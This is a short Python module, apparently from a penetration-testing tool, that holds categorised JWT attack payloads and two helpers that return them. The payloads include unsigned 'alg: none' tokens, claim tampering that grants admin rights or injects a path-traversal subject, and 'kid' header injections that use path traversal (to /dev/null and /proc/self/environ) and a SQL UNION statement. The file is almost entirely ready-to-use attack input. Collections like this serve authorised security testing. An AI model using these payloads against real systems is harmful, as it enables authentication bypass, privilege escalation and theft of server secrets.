"""JWT Module - Payloads"""
from typing import List, Dict

PAYLOADS: Dict[str, List[str]] = {
    "alg_none": [
        "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIn0.",
        "eyJhbGciOiJOb25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIn0.",
        "eyJhbGciOiJOT05FIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIn0.",
    ],
    "injection": [
        '{"sub":"admin","role":"admin"}',
        '{"sub":"1","admin":true}',
        '{"sub":"../../../etc/passwd"}',
    ],
    "kid_injection": [
        "kid: ../../../dev/null",
        "kid: /proc/self/environ",
        "kid: ' UNION SELECT 'secret'--",
    ],
}

def get_all_payloads() -> List[str]:
    result = []
    for category in PAYLOADS.values():
        result.extend(category)
    return result

def get_category(category: str) -> List[str]:
    return PAYLOADS.get(category, [])

__all__ = ['PAYLOADS', 'get_all_payloads', 'get_category']
